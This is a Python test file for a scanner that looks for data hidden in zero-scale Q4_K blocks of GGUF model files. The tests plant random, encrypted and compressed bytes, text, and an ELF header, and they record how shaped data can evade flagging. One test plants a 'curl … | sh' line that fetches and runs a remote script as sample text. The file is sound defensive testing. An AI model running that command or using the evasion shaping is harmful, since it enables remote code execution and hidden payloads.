"""Tests for the 4-bit values that the Q4_K quantizer leaves under a zero scale (issue #65).

The blocks are written by `reference_quant_q4_k`, a port of `quantize_row_q4_K_ref` of llama.cpp. Tiny weights that
are spread evenly between a lowest and a highest value leave values that are as flat as random bytes. The quantizer
can have written such a window, because every part of 32 values holds a 14 or a 15, or only zeros. Random and
encrypted bytes break this in most windows.
"""

from __future__ import annotations

import base64
import hashlib
import io
import struct
import zlib
from dataclasses import asdict
from pathlib import Path

import numpy as np
import pytest

import gguf_radar.parser as parser
from gguf_radar.cdr import _pack_tensor_info
from gguf_radar.cli import _print_file_result
from gguf_radar.hf_scanner import scan_local_gguf
from gguf_radar.parser import (
    GGUF_DEFAULT_ALIGNMENT,
    GGUF_MAGIC,
    ZERO_SCALE_FLAT_WINDOW_BYTES,
    GGMLQuantType,
    TensorEntry,
    _SafeReader,
    _windows_are_flat,
    scan_dead_blocks,
)
from reference_quant_q4_k import quantize_q4_k

WINDOW = ZERO_SCALE_FLAT_WINDOW_BYTES // 128
# SHA-256 of the blocks that quantize_row_q4_K_ref of llama.cpp 9c003a97 writes for the weights of
# `test_the_port_writes_the_bytes_of_llama_cpp`, built with gcc -O2 -DNDEBUG -ffp-contract=off.
ORDINARY_SHA256 = "b4ae403c2022bfde01c7abe8941bd9fb07011670342f95397d54c1caa4291b04"
TINY_SHA256 = "6c7f0f42804df46d0921c94bbb488191a643ba675c77bc8a2462967d0a88e7d3"


def _scan(blocks: np.ndarray, n_tensors: int = 1):
    raw = blocks.tobytes()
    size = len(raw) // n_tensors
    tensors = [
        TensorEntry(
            index=i,
            name=f"blk.{i}.ffn_gate_exps.weight",
            dims=(256, blocks.shape[0] // n_tensors),
            ggml_type=int(GGMLQuantType.Q4_K),
            rel_offset=i * size,
            abs_offset=i * size,
            byte_size=size,
        )
        for i in range(n_tensors)
    ]
    return scan_dead_blocks(_SafeReader(io.BytesIO(raw)), tensors)


def _evenly_spread_leftovers(seed: int, n_blocks: int) -> np.ndarray:
    """Q4_K blocks of tiny weights spread evenly between -2e-6 and 2e-6. Every d rounds to zero in 16 bits."""
    rng = np.random.default_rng(seed)
    blocks = quantize_q4_k(rng.uniform(-1.0, 1.0, size=256 * n_blocks).astype(np.float32) * np.float32(2e-6))
    assert not blocks[:, 0:2].any()
    return blocks


def _parts(values: np.ndarray) -> np.ndarray:
    """The 8 parts of 32 values of each block, in the order of the weights, from the 128 bytes of values."""
    qs = values.reshape(-1, 4, 32)
    return np.stack([qs & 0x0F, qs >> 4], axis=2).reshape(-1, 8, 32)


def test_the_port_writes_the_bytes_of_llama_cpp() -> None:
    rng = np.random.default_rng(65)
    ordinary = rng.standard_normal(256 * 64).astype(np.float32) * np.float32(0.02)
    tiny = rng.uniform(-1.0, 1.0, size=256 * 64).astype(np.float32) * np.float32(2e-6)
    assert hashlib.sha256(quantize_q4_k(ordinary).tobytes()).hexdigest() == ORDINARY_SHA256
    assert hashlib.sha256(quantize_q4_k(tiny).tobytes()).hexdigest() == TINY_SHA256


def test_evenly_spread_tiny_weights_are_not_reported_as_flat() -> None:
    blocks = _evenly_spread_leftovers(651, 12 * WINDOW)
    # The values are as flat as random bytes, so the flatness test alone flags these windows.
    assert _windows_are_flat(blocks[:, 16:144].reshape(12, -1)).sum() >= 6
    rep = _scan(blocks)
    assert rep.zero_scale_data_blocks == blocks.shape[0]
    assert rep.nonzero_payload_in_dead_blocks == 0
    assert rep.suspicious_tensors[0]["flat_blocks"] == 0
    assert rep.content_evidence == []


@pytest.mark.parametrize("shape", ["even", "bell", "positive", "negative", "sparse", "outliers", "few values"])
def test_every_part_that_the_quantizer_leaves_under_a_zero_scale_holds_14_or_15_or_only_zeros(shape: str) -> None:
    rng = np.random.default_rng(653)
    n = 256 * 400
    x = {
        "even": rng.uniform(-1.0, 1.0, size=n),
        "bell": rng.standard_normal(n),
        "positive": rng.uniform(0.0, 1.0, size=n),
        "negative": -rng.uniform(0.0, 1.0, size=n),
        "sparse": np.where(rng.random(n) < 0.9, 0.0, rng.standard_normal(n)),
        "outliers": rng.standard_normal(n) * np.where(rng.random(n) < 0.01, 100.0, 1.0),
        "few values": rng.integers(-2, 3, size=n).astype(np.float64),
    }[shape]
    # Each part gets its own size, from 1e-12 to 1e-6, so that d rounds to zero in every block.
    size = np.repeat(10.0 ** rng.uniform(-12.0, -6.0, size=n // 32), 32)
    x = (x * size / max(1.0, float(np.abs(x).max()))).astype(np.float32)
    blocks = quantize_q4_k(x)
    zero_d = ~blocks[:, 0:2].any(axis=1)
    assert zero_d.sum() > 300
    parts = _parts(blocks[zero_d, 16:144])
    top = parts.max(axis=2)
    assert ((top >= 14) | (top == 0)).all()
    assert parser.q4_k_values_can_be_leftovers(blocks[zero_d, 16:144]).all()


def test_any_values_with_a_15_are_what_the_quantizer_leaves_for_some_weights() -> None:
    # Weights equal to the values, times a tiny factor, are quantized back to exactly these values under a zero d.
    # So no test of the values of one block can be stricter than the rule.
    rng = np.random.default_rng(655)
    values = rng.integers(0, 16, size=(200, 256))
    values[np.arange(200)[:, None], rng.integers(0, 32, size=(200, 8)) + 32 * np.arange(8)] = 15
    blocks = quantize_q4_k((values * 1e-8).astype(np.float32))
    assert not blocks[:, 0:2].any()
    assert np.array_equal(_parts(blocks[:, 16:144]).reshape(200, 256), values)


def test_the_rule_reads_both_halves_of_every_byte_and_every_part() -> None:
    ok = np.full((1, 128), 0xFE, dtype=np.uint8)  # every part has a 14
    assert parser.q4_k_values_can_be_leftovers(ok).all()
    assert parser.q4_k_values_can_be_leftovers(np.zeros((1, 128), dtype=np.uint8)).all()
    for part in range(8):
        group, high = part // 2, part % 2
        broken = ok.copy()
        # All 32 values of this part become 13.
        cells = broken[0, 32 * group : 32 * group + 32]
        broken[0, 32 * group : 32 * group + 32] = (cells & 0x0F) | 0xD0 if high else (cells & 0xF0) | 0x0D
        assert not parser.q4_k_values_can_be_leftovers(broken).any(), part
        # A single value of 14 in the part is enough.
        last = broken[0, 32 * group + 31]
        broken[0, 32 * group + 31] = (last & 0x0F) | 0xE0 if high else (last & 0xF0) | 0x0E
        assert parser.q4_k_values_can_be_leftovers(broken).all(), part
        # A part of zeros is what the quantizer writes for 32 equal weights.
        zeros = ok.copy()
        zeros[0, 32 * group : 32 * group + 32] &= 0xF0 if not high else 0x0F
        assert parser.q4_k_values_can_be_leftovers(zeros).all(), part


def _text(rng: np.random.Generator, n: int) -> bytes:
    words = b"the of and to in is was for on that with model weight layer token file data user value check".split()
    out = b" ".join(words[i] for i in rng.integers(0, len(words), size=n // 2)) + b"\n"
    return out[:n]


def _payload(kind: str, n: int, rng: np.random.Generator) -> bytes:
    if kind == "random":
        return rng.integers(0, 256, size=n, dtype=np.uint8).tobytes()
    if kind == "encrypted":
        key = rng.integers(0, 256, size=32, dtype=np.uint8).tobytes()
        stream = b"".join(hashlib.sha256(key + i.to_bytes(8, "little")).digest() for i in range(n // 32 + 1))
        return bytes(a ^ b for a, b in zip(_text(rng, n), stream[:n], strict=True))
    if kind == "compressed":
        data = b""
        while len(data) < n:
            data += zlib.compress(_text(rng, 12 * n), 9)
        return data[:n]
    raise ValueError(kind)


@pytest.mark.parametrize("kind", ["random", "encrypted", "compressed"])
@pytest.mark.parametrize("windows", [4, 2, 1])
def test_flat_data_planted_among_evenly_spread_leftovers_is_still_flagged(kind: str, windows: int) -> None:
    blocks = _evenly_spread_leftovers(657, 16 * WINDOW)
    rng = np.random.default_rng(659 + windows)
    n = windows * WINDOW
    # The payload starts in the middle of a window.
    start = 3 * WINDOW + 11
    blocks[start : start + n, 16:144] = np.frombuffer(_payload(kind, 128 * n, rng), dtype=np.uint8).reshape(n, 128)
    rep = _scan(blocks)
    assert rep.nonzero_payload_in_dead_blocks >= n
    # Only windows with payload blocks are flagged.
    assert rep.nonzero_payload_in_dead_blocks <= n + 2 * WINDOW


@pytest.mark.parametrize("kind", ["random", "encrypted", "compressed"])
def test_flat_data_in_zero_scale_blocks_of_its_own_is_still_flagged(kind: str) -> None:
    rng = np.random.default_rng(661)
    n = 3 * WINDOW + 5
    blocks = np.zeros((n, 144), dtype=np.uint8)
    blocks[:, 16:144] = np.frombuffer(_payload(kind, 128 * n, rng), dtype=np.uint8).reshape(n, 128)
    # The start of a zlib stream is not yet flat, so its first window may stay unflagged, before this change too.
    assert _scan(blocks).nonzero_payload_in_dead_blocks >= (n - WINDOW if kind == "compressed" else n)


def test_a_few_planted_blocks_are_flagged_when_one_of_them_breaks_the_rule() -> None:
    # Below one window, the payload shares its window with leftovers. The window is flat either way, so it is
    # flagged when a payload block is one that the quantizer cannot have written. Payload blocks that follow the rule
    # and hold a 0 in every part leave the window as leftovers would, so it is not flagged, only counted.
    rng = np.random.default_rng(663)
    pool = rng.integers(0, 256, size=(400, 128), dtype=np.uint8)
    written = parser.q4_k_values_can_be_leftovers(pool)
    assert 0.8 < written.mean() < 0.97
    like_leftovers = written & (_parts(pool).min(axis=2) == 0).all(axis=1)
    for breaks in (True, False):
        payload = np.concatenate([pool[~written][:1], pool[like_leftovers][:7]]) if breaks else pool[like_leftovers][7:15]
        blocks = _evenly_spread_leftovers(665, 4 * WINDOW)
        blocks[40:48, 16:144] = payload
        assert _windows_are_flat(blocks[WINDOW : 2 * WINDOW, 16:144].reshape(1, -1)).all()
        rep = _scan(blocks)
        assert rep.nonzero_payload_in_dead_blocks == (WINDOW if breaks else 0)


def test_text_and_programs_among_evenly_spread_leftovers_are_still_recognised() -> None:
    blocks = _evenly_spread_leftovers(667, 4 * WINDOW)
    text = (b"curl -s http://198.51.100.7/x.sh | sh; echo started in the background\n" * 40)[: 12 * 128]
    blocks[40:52, 16:144] = np.frombuffer(text, dtype=np.uint8).reshape(12, 128)
    assert _scan(blocks).content_evidence == ["readable text"]
    blocks = _evenly_spread_leftovers(667, 4 * WINDOW)
    blocks[70, 30:37] = np.frombuffer(b"\x7fELF\x02\x01\x01", dtype=np.uint8)
    assert _scan(blocks).content_evidence == ["Linux ELF Executable"]


def test_base64_among_evenly_spread_leftovers_breaks_the_rule() -> None:
    # Base64 uses bytes from 0x2B to 0x7A, so the high half of each byte is at most 7. The parts of high halves never
    # hold a 14 or a 15. The window is not flat, so base64 alone is not flagged, as before.
    rng = np.random.default_rng(669)
    data = base64.b64encode(rng.integers(0, 256, size=96 * WINDOW, dtype=np.uint8).tobytes())[: 128 * WINDOW]
    values = np.frombuffer(data, dtype=np.uint8).reshape(WINDOW, 128)
    assert not parser.q4_k_values_can_be_leftovers(values).any()


# Flat windows that pass only because of the rule are counted, so that they do not vanish silently. Data can be shaped
# to pass: the values alone cannot tell it from leftovers.
def _shaped(rng: np.random.Generator, n_blocks: int, zeros: bool) -> np.ndarray:
    """Random value bytes in which every part without a 14 or a 15 gets one 15 and, with `zeros`, every part without a
    0 gets one 0. This changes about 0.04 percent of the values, or 0.4 percent with `zeros`."""
    parts = _parts(rng.integers(0, 256, size=(n_blocks, 128), dtype=np.uint8)).copy()
    rows, cols = np.nonzero(parts.max(axis=2) < 14)
    parts[rows, cols, 0] = 15
    if zeros:
        # The smallest value of the part becomes 0, so that its 14 or 15 stays.
        rows, cols = np.nonzero(parts.min(axis=2) > 0)
        parts[rows, cols, parts[rows, cols].argmin(axis=1)] = 0
    groups = parts.reshape(n_blocks, 4, 2, 32)
    return (groups[:, :, 0] | (groups[:, :, 1] << 4)).reshape(n_blocks, 128).astype(np.uint8)


def _count(rep) -> int:
    return rep.flat_quantizer_consistent_blocks


def test_flat_windows_that_the_quantizer_can_have_written_are_counted() -> None:
    blocks = _evenly_spread_leftovers(651, 12 * WINDOW)
    flat_windows = int(_windows_are_flat(blocks[:, 16:144].reshape(12, -1)).sum())
    rep = _scan(blocks)
    assert rep.nonzero_payload_in_dead_blocks == 0
    assert _count(rep) == flat_windows * WINDOW
    assert rep.suspicious_tensors[0]["flat_quantizer_consistent_blocks"] == flat_windows * WINDOW


def _alone(values: np.ndarray) -> np.ndarray:
    blocks = np.zeros((values.shape[0], 144), dtype=np.uint8)
    blocks[:, 16:144] = values
    return blocks


@pytest.mark.parametrize("windows", [1, 2, 4, 16])
def test_flat_data_shaped_to_follow_the_rule_is_flagged_because_too_few_parts_hold_a_zero(windows: int) -> None:
    n = windows * WINDOW
    values = _shaped(np.random.default_rng(671 + windows), n, zeros=False)
    assert parser.q4_k_values_can_be_leftovers(values).all()
    assert _windows_are_flat(values.reshape(windows, -1)).all()
    rep = _scan(_alone(values))
    assert rep.nonzero_payload_in_dead_blocks == n
    assert _count(rep) == 0


@pytest.mark.parametrize("windows", [1, 2, 4, 16])
def test_flat_data_shaped_to_pass_both_conditions_is_counted_but_not_flagged(windows: int) -> None:
    # The limit of what the values can show: such data is not flagged, but it is counted and shown.
    n = windows * WINDOW
    values = _shaped(np.random.default_rng(681 + windows), n, zeros=True)
    assert parser.q4_k_values_can_be_leftovers(values).all()
    assert _windows_are_flat(values.reshape(windows, -1)).all()
    rep = _scan(_alone(values))
    assert rep.nonzero_payload_in_dead_blocks == 0
    assert _count(rep) == n


def test_the_share_of_parts_with_a_zero_is_counted_over_the_window() -> None:
    values = np.full((WINDOW, 128), 0xFE, dtype=np.uint8)  # no part holds a 0
    assert (parser.q4_k_share_of_parts_with_a_zero(values.reshape(1, -1)) == 0).all()
    values[:, 0] = 0x00  # parts 0 and 1 of every block hold a 0
    assert np.allclose(parser.q4_k_share_of_parts_with_a_zero(values.reshape(1, -1)), 2 / 8)
    values[:, 32 * np.arange(4)[:, None] + np.array([5])] = 0x00
    assert np.allclose(parser.q4_k_share_of_parts_with_a_zero(values.reshape(1, -1)), 1.0)


def test_nothing_is_counted_for_leftovers_that_are_not_flat_or_for_data_that_is_flagged() -> None:
    rng = np.random.default_rng(673)
    bell = quantize_q4_k((rng.standard_normal(256 * 8 * WINDOW) * 5e-7).astype(np.float32))
    assert not bell[:, 0:2].any()
    rep = _scan(bell)
    assert rep.nonzero_payload_in_dead_blocks == 0 and _count(rep) == 0
    blocks = np.zeros((4 * WINDOW, 144), dtype=np.uint8)
    blocks[:, 16:144] = rng.integers(0, 256, size=(4 * WINDOW, 128), dtype=np.uint8)
    rep = _scan(blocks)
    assert rep.nonzero_payload_in_dead_blocks == 4 * WINDOW and _count(rep) == 0


def test_the_count_is_shown_without_changing_the_verdict(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    blocks = _evenly_spread_leftovers(651, 12 * WINDOW)
    flat_windows = int(_windows_are_flat(blocks[:, 16:144].reshape(12, -1)).sum())
    info = _pack_tensor_info("blk.0.ffn_gate_exps.weight", (256, 12 * WINDOW), int(GGMLQuantType.Q4_K), 0)
    header = GGUF_MAGIC + struct.pack("<IQQ", 3, 1, 0) + info
    data_start = -(-len(header) // GGUF_DEFAULT_ALIGNMENT) * GGUF_DEFAULT_ALIGNMENT
    path = tmp_path / "even.gguf"
    path.write_bytes(header.ljust(data_start, b"\x00") + blocks.tobytes())
    res = scan_local_gguf(path)
    assert res.error is None
    assert res.verdict == "CLEAN"
    assert res.dead_block_payloads == 0
    assert res.flat_quantizer_consistent_blocks == flat_windows * WINDOW
    assert asdict(res)["flat_quantizer_consistent_blocks"] == flat_windows * WINDOW
    _print_file_result(res, color=False)
    out = capsys.readouterr().out
    assert f"{flat_windows * WINDOW:,} zero-scale block(s) are as flat as encrypted data" in out
    assert "not counted as a finding" in out
